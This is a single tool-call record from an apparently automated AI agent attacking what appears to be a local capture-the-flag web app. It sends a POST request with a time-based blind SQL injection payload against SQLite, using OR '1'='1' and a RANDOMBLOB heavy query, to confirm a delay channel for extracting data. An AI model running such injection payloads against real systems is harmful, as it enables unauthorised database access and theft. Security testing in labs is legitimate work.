# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 重新执行时间盲注重查询验证，确认响应延迟是否可复现以建立提取信道

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 若响应时间\u003e5s则确认时间盲注可用，否则判定所有提取通道关闭并结束任务","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=test\u0026user_id=10032' OR '1'='1'; SELECT CASE WHEN (SELECT COUNT(*) FROM sqlite_master) \u003e 0 THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000)))) ELSE 1 END--\u0026password=knownpass123","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax)","show-request":"yes","timeout":20,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"重新执行时间盲注重查询验证，确认响应延迟是否可复现以建立提取信道","identifier":"sqli_time_blind_heavy_query_verify","next_movements":[{"id":"verify_known_password_write","op":"done"}]}
```

